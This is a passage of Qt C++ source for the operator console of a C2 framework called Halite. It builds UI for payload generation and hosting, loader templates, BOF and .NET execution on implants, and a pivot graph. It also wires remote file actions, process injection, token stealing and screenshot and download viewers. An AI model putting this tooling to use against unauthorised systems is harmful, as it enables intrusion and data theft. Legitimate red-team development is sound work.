    auto *payloadButtons = new QHBoxLayout;
    m_refreshPayloadsButton = new QPushButton(QStringLiteral("Refresh"));
    m_generatePayloadButton = new QPushButton(QStringLiteral("Generate payload..."));
    m_hostingButton = new QPushButton(QStringLiteral("Payload hosting..."));
    m_downloadPayloadButton = new QPushButton(QStringLiteral("Download"));
    m_deletePayloadButton = new QPushButton(QStringLiteral("Delete"));
    payloadButtons->addWidget(m_refreshPayloadsButton);
    payloadButtons->addWidget(m_generatePayloadButton);
    payloadButtons->addWidget(m_hostingButton);
    // At-a-glance hosting state (off / on with the endpoint / bind
    // error); the full URL with a payload id rides the context menu's
    // "Copy hosting URL".
    m_hostingStatusLabel = new QLabel;
    payloadButtons->addWidget(m_hostingStatusLabel);
    payloadButtons->addStretch(1);
    payloadButtons->addWidget(m_downloadPayloadButton);
    payloadButtons->addWidget(m_deletePayloadButton);
    payloadsLayout->addLayout(payloadButtons);

    m_payloadsTable = makeDataTable({QStringLiteral("ID"), QStringLiteral("Listener"),
                                     QStringLiteral("Agent"),
                                     QStringLiteral("Artifact"),
                                     QStringLiteral("Arch"),
                                     QStringLiteral("Host"),
                                     QStringLiteral("Kill date"),
                                     QStringLiteral("Status"),
                                     QStringLiteral("Size"),
                                     QStringLiteral("Created")});
    // Right-click quick actions on the payloads table — "Show full
    // details" opens the record's complete build config (sleep mask /
    // technique, transport, kill date, build log, ...).
    m_payloadsTable->setContextMenuPolicy(Qt::CustomContextMenu);
    connect(m_payloadsTable, &QTableWidget::customContextMenuRequested, this,
            &MainWindow::showPayloadsMenu);
    payloadsLayout->addWidget(m_payloadsTable);

    m_rightTabs->addTab(payloadsTab, QStringLiteral("Payloads"));

    // ---- Loaders tab: stored, editable loader templates (docs/protocol.md
    // "Loaders"). Templates are Crinja/Jinja text rendered around a bin
    // payload at download/hosting time — not per-payload build records.
    QWidget *loadersTab = nullptr;
    auto *loadersLayout = beginTabPage(loadersTab);

    auto *loaderButtons = new QHBoxLayout;
    m_refreshLoadersButton = new QPushButton(QStringLiteral("Refresh"));
    m_addLoaderButton = new QPushButton(QStringLiteral("New loader..."));
    m_editLoaderButton = new QPushButton(QStringLiteral("Edit..."));
    m_deleteLoaderButton = new QPushButton(QStringLiteral("Delete"));
    loaderButtons->addWidget(m_refreshLoadersButton);
    loaderButtons->addWidget(m_addLoaderButton);
    loaderButtons->addWidget(m_editLoaderButton);
    loaderButtons->addStretch(1);
    loaderButtons->addWidget(m_deleteLoaderButton);
    loadersLayout->addLayout(loaderButtons);

    m_loadersTable = makeDataTable({QStringLiteral("ID"), QStringLiteral("Name"),
                                    QStringLiteral("Kind"), QStringLiteral("Size"),
                                    QStringLiteral("Created"), QStringLiteral("Updated")});
    loadersLayout->addWidget(m_loadersTable);

    m_rightTabs->addTab(loadersTab, QStringLiteral("Loaders"));

    // ---- BOFs tab: stored COFF objects (docs/protocol.md "BOFs"). Upload
    // here; right-click a row for Info / Delete / Run on implant. The
    // command bar also accepts `bof <name-or-id>` — both ride the same task
    // path, so the output lands in the console like any other command.
    QWidget *bofsTab = nullptr;
    auto *bofsLayout = beginTabPage(bofsTab);

    auto *bofButtons = new QHBoxLayout;
    m_refreshBofsButton = new QPushButton(QStringLiteral("Refresh"));
    m_uploadBofButton = new QPushButton(QStringLiteral("Upload..."));
    bofButtons->addWidget(m_refreshBofsButton);
    bofButtons->addWidget(m_uploadBofButton);
    bofButtons->addStretch(1);
    bofsLayout->addLayout(bofButtons);

    m_bofsTable = makeDataTable({QStringLiteral("ID"), QStringLiteral("Name"),
                                 QStringLiteral("SHA256"),
                                 QStringLiteral("Size"),
                                 QStringLiteral("Created")});
    m_bofsTable->setContextMenuPolicy(Qt::CustomContextMenu);
    connect(m_bofsTable, &QTableWidget::customContextMenuRequested, this,
            &MainWindow::showBofsMenu);
    bofsLayout->addWidget(m_bofsTable);

    m_rightTabs->addTab(bofsTab, QStringLiteral("BOFs"));

    // ---- Dotnet tab: stored .NET executables (docs/protocol.md "Dotnet").
    // Upload here; right-click a row for Info / Delete / Run on implant.
    // The command bar also accepts `dotnet inline|subproc
    // <name[@version]-or-id>` — the mode is explicit everywhere (inline =
    // .NET Framework hosting in the implant, subproc = a spawned process).
    QWidget *dotnetsTab = nullptr;
    auto *dotnetsLayout = beginTabPage(dotnetsTab);

    auto *dotnetButtons = new QHBoxLayout;
    m_refreshDotnetsButton = new QPushButton(QStringLiteral("Refresh"));
    m_uploadDotnetButton = new QPushButton(QStringLiteral("Upload..."));
    dotnetButtons->addWidget(m_refreshDotnetsButton);
    dotnetButtons->addWidget(m_uploadDotnetButton);
    dotnetButtons->addStretch(1);
    dotnetsLayout->addLayout(dotnetButtons);

    m_dotnetsTable = makeDataTable({QStringLiteral("ID"), QStringLiteral("Name"),
                                    QStringLiteral("SHA256"),
                                    QStringLiteral("Size"),
                                    QStringLiteral("Created"),
                                    QStringLiteral(".net version")});
    m_dotnetsTable->setContextMenuPolicy(Qt::CustomContextMenu);
    connect(m_dotnetsTable, &QTableWidget::customContextMenuRequested, this,
            &MainWindow::showDotnetsMenu);
    dotnetsLayout->addWidget(m_dotnetsTable);

    m_rightTabs->addTab(dotnetsTab, QStringLiteral("Dotnet"));

    // ---- Graph tab: the session visualization graph (Cobalt Strike pivot
    // graph style). One node per implant (cyan = active, red dashed =
    // killed), hexagonal nodes for the C2 listeners (egress points), grey
    // edges agent->listener, pink edges parent->child for beacon->beacon
    // pivot chains (parent_agent_id). Layered right-to-left layout: the
    // listener column sits at the far right, root agents next to it,
    // chained agents fan outward to the left by depth. Detach works like
    // every other tab.
    auto *graphLayout = beginTabPage(m_graphPane);
    m_graphPane->setObjectName(QStringLiteral("graphPane"));

    auto *graphButtons = new QHBoxLayout;
    auto *graphRefreshButton = new QPushButton(QStringLiteral("Refresh"));
    graphRefreshButton->setToolTip(
        QStringLiteral("Re-fetch the agent and listener lists for the graph"));
    auto *graphResetButton = new QPushButton(QStringLiteral("Reset view"));
    graphResetButton->setToolTip(
        QStringLiteral("Fit the whole graph into the view (Ctrl+0)"));
    connect(graphRefreshButton, &QPushButton::clicked, this, [this]() {
        refreshAgents();
        refreshListeners();
    });
    connect(graphResetButton, &QPushButton::clicked, m_graphView,
            &GraphView::resetView);
    auto *graphHint = new QLabel(QStringLiteral(
        "drag node = move · drag canvas = pan · wheel / Ctrl+±0 = zoom · "
        "click = select · double-click = console · right-click = actions"));
    graphHint->setObjectName(QStringLiteral("graphHint"));
    graphButtons->addWidget(graphRefreshButton);
    graphButtons->addWidget(graphResetButton);
    graphButtons->addWidget(graphHint);
    graphButtons->addStretch(1);
    graphLayout->addLayout(graphButtons);

    m_graphView = new GraphView;
    m_graphView->setObjectName(QStringLiteral("graphView"));
    m_graphView->setToolTip(QStringLiteral(
        "Session graph\n"
        "Rectangles: implants — cyan border = active, red dashed = killed, "
        "gold shield = High/System integrity (privileged)\n"
        "Hexagons: C2 listeners (egress points), kind and port underneath\n"
        "Grey edges: agent -> listener (C2 egress)\n"
        "Pink edges: beacon->beacon pivot chains (parent -> child)\n"
        "Drag a node to rearrange it (the next structural change re-lays "
        "the graph out); drag the canvas to pan\n"
        "Click a node to select that implant; the Agents table, command bar\n"
        "and bottom panels follow the selection"));
    graphLayout->addWidget(m_graphView, 1);

    m_rightTabs->addTab(m_graphPane, QStringLiteral("Graph"));

    m_rightTabs->setMovable(true);
    // Each tab also gets its themed × button (registerTabToggle installs
    // it — the stock QTabBar close button paints a fixed grey glyph QSS
    // can't recolour). Clicking one hides the tab; the page stays alive
    // (hidden inside the widget) so the View menu can re-open it. Same
    // treatment for both strips.
    for (int i = 0; i < m_rightTabs->count(); ++i) {
        m_tabOrder.append(m_rightTabs->widget(i));
        m_rightTabs->setTabToolTip(
            i, QStringLiteral("Drag along the bar to reorder. Drag away or right-click to detach."));
        registerTabToggle(m_rightTabs->widget(i), m_rightTabs->tabText(i),
                          m_rightTabs->tabToolTip(i), /*bottom=*/false);
    }
    connect(m_rightTabs->tabBar(), &QTabBar::tabMoved, this, [this]() {
        // Qt has updated the stack. Reorder only the docked slots so floating
        // pages can return in any order without shifting each other.
        int index = 0;
        for (QWidget *&page : m_tabOrder) {
            if (m_rightTabs->indexOf(page) >= 0) {
                page = m_rightTabs->widget(index++);
            }
        }
    });
    m_rightTabs->tabBar()->installEventFilter(this);

    // ---- resizable split: the tab board (agents/jobs/...) on top, the
    // console log strip below, drag the border between them to give
    // either more room (the old fixed 220px console cap is gone).
    auto *layoutSplitter = new QSplitter(Qt::Vertical);
    layoutSplitter->setObjectName(QStringLiteral("layoutSplitter"));
    layoutSplitter->setChildrenCollapsible(false);
    layoutSplitter->addWidget(m_rightTabs);

    // ---- bottom pane: the console log, the implant's filesystem browser
    // and its process tree share the strip as tabs (Cobalt Strike keeps
    // its viewers down here too). The panel border comes from the
    // consolePane QSS rule; the tab widget itself frames nothing.
    auto *consolePane = new QWidget;
    consolePane->setObjectName(QStringLiteral("consolePane"));
    auto *consolePaneLayout = new QVBoxLayout(consolePane);
    consolePaneLayout->setContentsMargins(4, 4, 4, 4);
    consolePaneLayout->setSpacing(4);

    m_bottomTabs = new QTabWidget;
    m_bottomTabs->setObjectName(QStringLiteral("bottomTabs"));

    auto *consoleTab = new QWidget;
    auto *consoleRow = new QHBoxLayout(consoleTab);
    consoleRow->setContentsMargins(0, 0, 0, 0);
    m_console = new QPlainTextEdit;
    m_console->setObjectName(QStringLiteral("console"));
    m_console->setReadOnly(true);
    m_console->setMaximumBlockCount(5000);
    m_console->setMinimumHeight(100);
    // Log-level dropdown beside the log: Info (default) keeps the console
    // to operator interactions and their results; Debug adds the implant
    // telemetry (check-ins, task lifecycle pings).
    m_logLevelBox = new QComboBox;
    m_logLevelBox->setObjectName(QStringLiteral("logLevel"));
    m_logLevelBox->addItem(QStringLiteral("Info"), kLogInfo);
    m_logLevelBox->addItem(QStringLiteral("Debug"), kLogDebug);
    m_logLevelBox->setToolTip(QStringLiteral(
        "Log level\n"
        "Info:  your commands, their results, server confirmations, errors\n"
        "Debug: + implant telemetry (check-ins, task lifecycle)"));
    connect(m_logLevelBox, QOverload<int>::of(&QComboBox::currentIndexChanged),
            this,
            [this](int) {
                m_logLevel = m_logLevelBox->currentData().toInt();
                renderConsole();
            });
    consoleRow->addWidget(m_console, 1);
    consoleRow->addWidget(m_logLevelBox, 0, Qt::AlignTop);
    m_bottomTabs->addTab(consoleTab, QStringLiteral("Console"));
    m_consolePage = consoleTab; // the graph's "open console" targets this page

    // Filesystem browser: one enum_dir task per folder, on demand.
    m_filesBrowser = new FilesBrowser;
    m_filesBrowser->setObjectName(QStringLiteral("filesBrowser"));
    m_bottomTabs->addTab(m_filesBrowser, QStringLiteral("Files"));
    connect(m_filesBrowser, &FilesBrowser::fetchDir, this,
            &MainWindow::onFetchDir);
    // File-list right-click actions route through the command bar's
    // machinery (echo + dispatch memory + beacon-style result rendering)
    // on the implant the Files tab shows. The signal carries the OWNING
    // agent id: the command targets that implant explicitly, so a
    // selection change while the action is in flight cannot retarget it
    // (audit §3.3). Delete is a destructive remote action and gets the
    // same confirmation as every other delete (audit §6.1).
    connect(m_filesBrowser, &FilesBrowser::downloadFile, this,
            [this](const QString &agentId, const QString &path) {
                runCommandLine(QStringLiteral("download %1").arg(path), agentId);
            });
    connect(m_filesBrowser, &FilesBrowser::deleteFile, this,
            [this](const QString &agentId, const QString &path) {
                if (confirmDestructive(
                        this, QStringLiteral("Delete remote file"),
                        QStringLiteral("Delete %1 on implant %2? The file is "
                                       "gone from the implant — this cannot be "
                                       "undone.")
                            .arg(path, agentId))) {
                    runCommandLine(QStringLiteral("del %1").arg(path), agentId);
                }
            });
    connect(m_filesBrowser, &FilesBrowser::catFile, this,
            [this](const QString &agentId, const QString &path) {
                runCommandLine(QStringLiteral("cat %1").arg(path), agentId);
            });
    connect(m_filesBrowser, &FilesBrowser::uploadFile, this,
            [this](const QString &agentId, const QString &remoteDir) {
                onFilesUpload(remoteDir, agentId);
            });

    // Process hierarchy from the implant's ps output.
    m_processTree = new ProcessTree;
    m_processTree->setObjectName(QStringLiteral("processTree"));
    m_bottomTabs->addTab(m_processTree, QStringLiteral("Processes"));
    connect(m_processTree, &ProcessTree::refreshRequested, this, [this]() {
        // The tree's own implant, not whatever is selected right now
        // (audit §3.3).
        runCommandLine(QStringLiteral("ps"), m_processTree->agentId());
    });
    // Right-click → "Inject" submenu on a process row: the tree emits the
    // technique + the row's pid; the dialog prefills the target.
    connect(m_processTree, &ProcessTree::injectRequested, this,
            &MainWindow::quickActionInject);
    // Right-click → "Steal Token" on a process row: duplicate that
    // process's token into the implant's vault.
    connect(m_processTree, &ProcessTree::stealTokenRequested, this,
            &MainWindow::quickActionStealToken);
    // Right-click → "Kill" on a process row: terminate that process.
    connect(m_processTree, &ProcessTree::killRequested, this,
            &MainWindow::quickActionKillProcess);

    // Screenshots tab: a gallery of every capture the selected implant
    // has taken (completed screenshot tasks). Agent-scoped like Jobs;
    // refreshed on selection and live as new captures land. Lives in
    // the bottom tab bar next to Processes.
    m_screenshotsViewer = new ScreenshotsViewer;
    m_screenshotsViewer->setObjectName(QStringLiteral("screenshotsViewer"));
    m_bottomTabs->addTab(m_screenshotsViewer, QStringLiteral("Screenshots"));
    connect(m_screenshotsViewer, &ScreenshotsViewer::refreshRequested, this,
            [this]() {
                if (!m_selectedAgentId.isEmpty()) {
                    m_api.listScreenshots(m_selectedAgentId);
                }
            });

    // Downloads tab: every file the selected implant has pulled with the
    // `download` task (the server's `downloads` table). Agent-scoped like
    // Screenshots; refreshed on selection and live as new downloads land.
    // Saving a row streams the stored bytes to the chosen local path.
    m_downloadsViewer = new DownloadsViewer;
    m_downloadsViewer->setObjectName(QStringLiteral("downloadsViewer"));
    m_bottomTabs->addTab(m_downloadsViewer, QStringLiteral("Downloads"));
    connect(m_downloadsViewer, &DownloadsViewer::refreshRequested, this,
            [this]() {
                if (!m_selectedAgentId.isEmpty()) {
                    m_api.listDownloads(m_selectedAgentId);
                }
            });
    connect(m_downloadsViewer, &DownloadsViewer::saveRequested, this,
            &MainWindow::saveDownload);
    // Preview and TXT content search share the raw-bytes endpoint. The
    // content-search flag keeps the two request families independent, so
    // selecting a row does not cancel a background scan (and vice versa).
    connect(m_downloadsViewer, &DownloadsViewer::previewRequested, this,
            [this](qint64 downloadId, qint64 expectedSize,
                   const QString &expectedSha256) {
                m_api.fetchDownloadBytes(downloadId, expectedSize,
                                         expectedSha256);
            });
    connect(m_downloadsViewer, &DownloadsViewer::contentSearchRequested, this,
            [this](qint64 downloadId, qint64 expectedSize,
                   const QString &expectedSha256) {
                m_api.fetchDownloadBytes(downloadId, expectedSize,
                                         expectedSha256, /*contentSearch=*/true);
            });
    connect(m_downloadsViewer, &DownloadsViewer::cancelContentSearchRequested,
            this, [this] {
                m_api.cancelDownloadFetches(QStringLiteral("download-search:"));
            });

    // Bottom strip tabs get the SAME treatment as the main strip (audit
    // §6.8 — the tooltips and the README promise every tab can be dragged
    // off or detached, but only the right bar had the handling): movable
    // bar, drag-off-to-detach, right-click detach menu, themed × button.
    // The separator keeps the View menu grouped (main-strip toggles above,
    // bottom below).
    m_viewMenu->addSeparator();
    m_bottomTabs->setMovable(true);
    for (int i = 0; i < m_bottomTabs->count(); ++i) {
        m_bottomTabOrder.append(m_bottomTabs->widget(i));
        m_bottomTabs->setTabToolTip(
            i, QStringLiteral("Drag along the bar to reorder. Drag away or right-click to detach."));
        registerTabToggle(m_bottomTabs->widget(i), m_bottomTabs->tabText(i),
                          m_bottomTabs->tabToolTip(i), /*bottom=*/true);
    }
    connect(m_bottomTabs->tabBar(), &QTabBar::tabMoved, this, [this]() {
        // Qt has updated the stack. Reorder only the docked slots so
        // floating pages can return in any order without shifting each
        // other (same rule as the main strip).
        int index = 0;
        for (QWidget *&page : m_bottomTabOrder) {
            if (m_bottomTabs->indexOf(page) >= 0) {
                page = m_bottomTabs->widget(index++);
            }
        }
    });
    m_bottomTabs->tabBar()->installEventFilter(this);

    consolePaneLayout->addWidget(m_bottomTabs);

    layoutSplitter->addWidget(consolePane);
    layoutSplitter->setStretchFactor(0, 3); // tabs keep the bulk of the room
    layoutSplitter->setStretchFactor(1, 1);
    root->addWidget(layoutSplitter, 1);

    // ---- command bar along the very bottom: appears when an implant is
    // selected, Cobalt Strike beacon-console style (prompt + typeable line;
    // up/down recalls history, tab completes the command name).
    m_commandBar = new QWidget;
    m_commandBar->setObjectName(QStringLiteral("commandBar"));
    auto *commandLayout = new QHBoxLayout(m_commandBar);
    commandLayout->setContentsMargins(6, 4, 6, 4);
    m_commandPrompt = new QLabel(QStringLiteral("BEACON >"));
    m_commandPrompt->setObjectName(QStringLiteral("commandPrompt"));
    m_commandEdit = new QLineEdit;
    m_commandEdit->setObjectName(QStringLiteral("commandEdit"));
    m_commandEdit->setPlaceholderText(QStringLiteral(
        "type a command — help lists them; up/down = history, tab = complete"));
    m_commandEdit->installEventFilter(this);
    commandLayout->addWidget(m_commandPrompt);
    commandLayout->addWidget(m_commandEdit, 1);
    m_commandBar->setVisible(false);
    root->addWidget(m_commandBar);

    setCentralWidget(central);

    // One spacing value for every status-bar item keeps the counts, server
    // identity, optional hosting state, and transient messages aligned.
    statusBar()->layout()->setSpacing(6);

    // ---- status line, LEFT-anchored: cached collection counts, connection
    // state, payload-hosting state, then transient messages — all plain
    // addWidget() widgets laid out left-to-right, never QStatusBar::showMessage.
    // Qt hides every non-permanent widget while a temporary showMessage() is up
    // (hideOrShow), which would hide these labels behind "connect first"-style
    // notices; routing messages through the message label below keeps everything
    // visible at all times. The counts label is updated in place as each cached
    // collection arrives, without a show/hide cycle.
    m_countsLabel = new QLabel;
    m_countsLabel->setObjectName(QStringLiteral("statusCounts"));
    m_countsLabel->setToolTip(QStringLiteral("Cached server collection counts"));
    statusBar()->addWidget(m_countsLabel);
    updateStatusCounts();

    // The connection string ("user - server:port", filled in at login
    // — the old host/port/token connection bar is gone, the login
    // dialog knows the server), green while the event hub is
    // connected, red once it drops. The colour rides a dynamic
    // property the QSS keys off (theme.cpp QLabel#connStatus).
    m_connLabel = new QLabel(QStringLiteral("disconnected"));
    m_connLabel->setObjectName(QStringLiteral("connStatus"));
    m_connLabel->setProperty("connected", false);
    m_connLabel->setToolTip(QStringLiteral(
        "Server connection\n"
        "user - server:port\n"
        "green: event hub connected · red: disconnected "
        "(the WebSocket reconnects automatically)"));
    statusBar()->addWidget(m_connLabel);

    // Payload hosting indicator, sitting right next to the connection
    // label: "| PldSrv: On" while the second HTTP surface is serving,
    // hidden when it's off (cyan per the QSS — one accent step off the
    // connection label's green so the two read as siblings). The full
    // endpoint is in the tooltip; visibility is driven by
    // updateHostingStatusLabel.
    m_hostingServerLabel = new QLabel;
    m_hostingServerLabel->setObjectName(QStringLiteral("hostingServer"));
    m_hostingServerLabel->hide();
    statusBar()->addWidget(m_hostingServerLabel);

    // Transient messages land HERE (left of nothing, right of the
    // labels): a stretch-1 widget so the pair above keeps a fixed
    // position while long messages truncate at the window edge.
    m_statusMessage = new QLabel;
    m_statusMessage->setObjectName(QStringLiteral("statusMessage"));
    m_statusMessage->setWordWrap(false);
    statusBar()->addWidget(m_statusMessage, 1);
}

// ------------------------------------------------------------------ menu bar

void MainWindow::buildMenuBar()
{
    QMenuBar *bar = menuBar();

    QMenu *fileMenu = bar->addMenu(QStringLiteral("&File"));
    auto *connectAction = fileMenu->addAction(QStringLiteral("&Connect"));
    connectAction->setToolTip(QStringLiteral(
        "Reconnect with the credentials from the login dialog "
        "(the WebSocket reconnects on its own)"));
    connect(connectAction, &QAction::triggered, this, &MainWindow::connectToServer);
    fileMenu->addSeparator();
    auto *exitAction = fileMenu->addAction(QStringLiteral("E&xit"));
    connect(exitAction, &QAction::triggered, this, &MainWindow::close);

    QMenu *editMenu = bar->addMenu(QStringLiteral("&Edit"));
    auto *clearLogAction = editMenu->addAction(QStringLiteral("Clear &log"));
    clearLogAction->setToolTip(QStringLiteral(
        "Clears the console buffers (general log and every implant's log)"));
    connect(clearLogAction, &QAction::triggered, this, [this]() {
        m_generalLog.clear();
        m_agentLogs.clear();
        renderConsole();
    });

    // View: one checkable toggle per tab, registered as each tab is built
    // (registerTabToggle). Checked = docked in its strip; unchecking it (or
    // the tab's × button) hides it, re-checking re-docks it at its slot.
    m_viewMenu = bar->addMenu(QStringLiteral("&View"));

    // Docs: the static documentation dialog — what Halite is and how it
    // works (beacons, listeners, payloads, pivot beacons, ...). The
    // second action jumps straight to the command bar's help table,
    // rendered through the SAME shared text (commandReferenceText).
    QMenu *docsMenu = bar->addMenu(QStringLiteral("&Docs"));
    auto *howAction = docsMenu->addAction(
        QStringLiteral("How Halite works..."));
    howAction->setToolTip(QStringLiteral(
        "What Halite is and how it works — beacons, listeners, "
        "payloads, pivot beacons"));
    connect(howAction, &QAction::triggered, this,
            [this]() { showDocs(DocsDialog::kOverview); });
    auto *commandsAction = docsMenu->addAction(
        QStringLiteral("Command reference..."));
    commandsAction->setToolTip(QStringLiteral(
        "The command bar's full command table (the same text `help` "
        "prints)"));
    connect(commandsAction, &QAction::triggered, this,
            [this]() { showDocs(DocsDialog::kCommandReference); });
}

void MainWindow::registerTabToggle(QWidget *page, const QString &title,
                                   const QString &tip, bool bottom)
{
    TabToggle entry;
    entry.page = page;
    entry.title = title;
    entry.tip = tip;
    entry.bottom = bottom;
    // One themed × button per page for its whole life: closing the tab
    // parks the button (hidden inside the bar), re-docking re-attaches
    // this very one — no deletions, no duplicates, no stale glyphs.
    entry.closeButton = makeTabCloseButton(page);
    QTabWidget *tabs = bottom ? m_bottomTabs : m_rightTabs;
    if (tabs->indexOf(page) >= 0) {
        tabs->tabBar()->setTabButton(tabs->indexOf(page), QTabBar::RightSide,
                                     entry.closeButton);
    }
    entry.action = m_viewMenu->addAction(title);
    entry.action->setCheckable(true);
    entry.action->setChecked(true);
    entry.action->setToolTip(QStringLiteral(
        "Show or hide the \"%1\" tab — re-open a closed tab from here").arg(title));
    connect(entry.action, &QAction::triggered, this, [this, page, bottom]() {
        QTabWidget *tabs = bottom ? m_bottomTabs : m_rightTabs;
        if (tabs->indexOf(page) >= 0) {
            hideTab(page);
        } else {
            showTab(page);
        }
    });
    m_tabToggles.append(entry);
}

// Qt 6.12's QTabBar::removeTab deleteLater()s the removed tab's custom
// side widgets, so a tab's × button must be unhooked before the tab goes
// away: setTabButton(index, pos, nullptr) hides the button and clears the
// tab's pointer without deleting it. The button stays a hidden child of
// the bar (parked) until re-docking re-attaches it.
static QToolButton *parkTabCloseButton(QTabWidget *tabs, int index)
{
    auto *button = qobject_cast<QToolButton *>(
        tabs->tabBar()->tabButton(index, QTabBar::RightSide));
    tabs->tabBar()->setTabButton(index, QTabBar::RightSide, nullptr);
    return button;
}

// The themed × for a tab: same treatment as the title bar's window
// buttons — a text glyph the QSS colours (the stock close button paints
// a fixed grey pixmap QSS can't reach). One per page, created by
// registerTabToggle; clicking hides the tab, the View menu re-opens it.
QToolButton *MainWindow::makeTabCloseButton(QWidget *page)
{
    auto *button = new QToolButton;
    button->setObjectName(QStringLiteral("tabCloseButton"));
    button->setText(QStringLiteral("×"));
    button->setFocusPolicy(Qt::NoFocus);
    button->setAutoRaise(true);
    button->setAccessibleName(QStringLiteral("Close tab"));
    button->setToolTip(QStringLiteral("Close tab\n(the View menu re-opens it)"));
    connect(button, &QToolButton::clicked, this, [this, page]() {
        hideTab(page);
    });
    return button;
}

// Closes a tab: drops it from its strip but keeps the page alive (hidden
// inside the tab widget) so the View toggle can re-open it. Same mechanic
// detach uses, minus the floating window. The × button is parked (hidden
// inside the bar) before the tab is removed; re-docking re-attaches it.
void MainWindow::hideTab(QWidget *page)
{
    if (m_rightTabs->indexOf(page) >= 0) {
        const int index = m_rightTabs->indexOf(page);
        parkTabCloseButton(m_rightTabs, index);
        m_rightTabs->removeTab(index);
    } else if (m_bottomTabs->indexOf(page) >= 0) {
        const int index = m_bottomTabs->indexOf(page);
        parkTabCloseButton(m_bottomTabs, index);
        m_bottomTabs->removeTab(index);
    } else {
        return; // already hidden, or floating in its own window
    }
    updateTabToggles();
}

// Re-docks a hidden tab at its original slot in its strip and selects it.
// The slot is computed from the dock-order list exactly like detach's
// re-dock callback, so re-opened tabs land back where they were. Also the
// entry point for the quick actions: a viewer that was closed comes back.
void MainWindow::showTab(QWidget *page)
{
    // A page still floating in its own window is re-docked by closing
    // that window first (the Close handling runs the reattach callback,
    // which re-inserts the page at its original slot) — the View menu
    // must not re-dock "behind" the floating window and leave an empty
    // top-level behind whose later close would re-dock a second time
    // (audit §6.8).
    closeDetachedWindowFor(page);
    for (const TabToggle &entry : m_tabToggles) {
        if (entry.page != page) {
            continue;
        }
        QTabWidget *tabs = entry.bottom ? m_bottomTabs : m_rightTabs;
        if (tabs->indexOf(page) >= 0) {
            tabs->setCurrentWidget(page); // already docked: just select it
            return;
        }
        const QList<QWidget *> &order =
            entry.bottom ? m_bottomTabOrder : m_tabOrder;
        int target = 0;
        for (QWidget *prior : order) {
            if (prior == page) {
                break;
            }
            if (tabs->indexOf(prior) >= 0) {
                ++target;
            }
        }
        tabs->insertTab(target, page, entry.title);
        tabs->setTabToolTip(target, entry.tip);
        tabs->tabBar()->setTabButton(target, QTabBar::RightSide,
                                     entry.closeButton); // the page's own ×
        tabs->setCurrentWidget(page);
        updateTabToggles();
        return;
    }
}

// Keeps the View menu's check states in sync with the strips: checked =
// the tab is docked (closed or floating in a window both uncheck it).
void MainWindow::updateTabToggles()
{
    for (const TabToggle &entry : m_tabToggles) {
        QTabWidget *tabs = entry.bottom ? m_bottomTabs : m_rightTabs;
        entry.action->setChecked(tabs->indexOf(entry.page) >= 0);
    }
}

// ---------------------------------------------------------- detachable panes

// Hosts *pane* in a floating window with a small header (title + Dock
// button). The *reattach* callback puts the pane back where it came from;
// it runs from eventFilter's Close handling, so both closing the window
// and pressing Dock re-dock the pane first (WA_DeleteOnClose then
// destroys the empty window — the pane was re-parented away before that).
QWidget *MainWindow::spawnDetachedWindow(QWidget *pane, const QString &title,
                                         std::function<void()> reattach)
{
    auto *win = new QWidget(nullptr, Qt::Window);
    win->setWindowTitle(title);
    win->setAttribute(Qt::WA_DeleteOnClose);

    auto *layout = new QVBoxLayout(win);
    layout->setContentsMargins(6, 6, 6, 6);

    auto *dockButton = new QPushButton(QStringLiteral("Dock"));
    dockButton->setObjectName(QStringLiteral("detachDockButton"));
    dockButton->setToolTip(QStringLiteral(
        "Back into the main window\n(closing this window re-docks too)"));
    applyWindowFrame(win, dockButton);
    layout->addWidget(pane, 1);
    // A tab page torn out of the QTabWidget stack stays explicitly hidden
    // (removeTab hid it); clear that flag or the floating window renders
    // just the header. Harmless for panes that were already visible.
    pane->show();

    connect(dockButton, &QPushButton::clicked, win, [win]() { win->close(); });
    m_detachedPanes.insert(win, reattach);
    // Reverse index (audit §6.8): a re-dock arriving through the View
    // menu while the pane is still floating has to close THIS window —
    // otherwise the re-dock leaves an empty floating window behind, and
    // closing it later runs the reattach callback a second time.
    m_detachedOwners.insert(pane, win);
    win->installEventFilter(this);

    win->resize(pane->size().expandedTo(QSize(560, 400)));
    win->show();
    return win;
}

// Closes the floating window hosting *page* (its re-dock callback runs
// from the Close handling, then the empty window dies). No-op when the
// page is docked.
void MainWindow::closeDetachedWindowFor(QWidget *page)
{
    auto it = m_detachedOwners.find(page);
    if (it == m_detachedOwners.end()) {
        return;
    }
    QWidget *win = it.value();
    m_detachedOwners.erase(it);
    // The Close event's handler erases the m_detachedPanes entry and
    // runs the re-dock; closing here re-docks the pane BEFORE the caller
    // proceeds, so the View menu's re-dock lands on an already-docked
    // page (the "select it" branch) instead of double-docking.
    if (win) {
        win->close();
    }
}

void MainWindow::closeEvent(QCloseEvent *event)
{
    // File → Exit (and the window's own ×) must actually quit even with
    // a detached pane floating: the parentless top-level window would
    // otherwise keep the application alive (audit §6.8). Close every
    // floating window first — each re-docks its pane, which is harmless
    // on the way out.
    const QList<QWidget *> windows = m_detachedPanes.keys();
    for (QWidget *win : windows) {
        if (win && win->isVisible()) {
            win->close();
        }
    }
    m_detachedPanes.clear();
    m_detachedOwners.clear();
    QMainWindow::closeEvent(event);
}

void MainWindow::handleTabMouse(QMouseEvent *mouse, QTabWidget *tabs)
{
    if (mouse->button() != Qt::LeftButton) {
        return;
    }

    auto *bar = tabs->tabBar();
    const QPoint pos = mouse->position().toPoint();
    if (mouse->type() == QEvent::MouseButtonPress) {
        // The index can change during a drag, so remember the page itself.
        m_pressedTab = tabs->widget(bar->tabAt(pos));
        return;
    }

    QWidget *page = m_pressedTab;
    m_pressedTab = nullptr;
    // Allow a little vertical drift and horizontal drags past the last tab.
    const int margin = QApplication::startDragDistance();
    const QRect strip(0, 0, tabs->width(), bar->height());
    if (!page || strip.adjusted(-margin, -margin, margin, margin).contains(pos)) {
        return;
    }

    // Let QTabBar finish the drag before removing the tab.
    const QPoint drop = mouse->globalPosition().toPoint();
    const bool bottom = tabs == m_bottomTabs;
    QTimer::singleShot(0, this, [this, page, drop, bottom, tabs]() {
        auto *win = detachTabAt(tabs->indexOf(page), bottom);
        auto *screen = QApplication::screenAt(drop);
        if (!win || !screen) {
            return;
        }

        const QRect area = screen->availableGeometry();
        const QSize frame = win->frameSize() - win->size();
        win->resize(win->size().boundedTo(area.size() - frame));
        const QSize size = win->frameSize().boundedTo(area.size());
        win->move(qBound(area.left(), drop.x() - size.width() / 2,
                         area.right() - size.width() + 1),
                  qBound(area.top(), drop.y(), area.bottom() - size.height() + 1));
    });
}

QWidget *MainWindow::detachTabAt(int index)
{
    return detachTabAt(index, /*bottom=*/false);
}

QWidget *MainWindow::detachTabAt(int index, bool bottom)
{
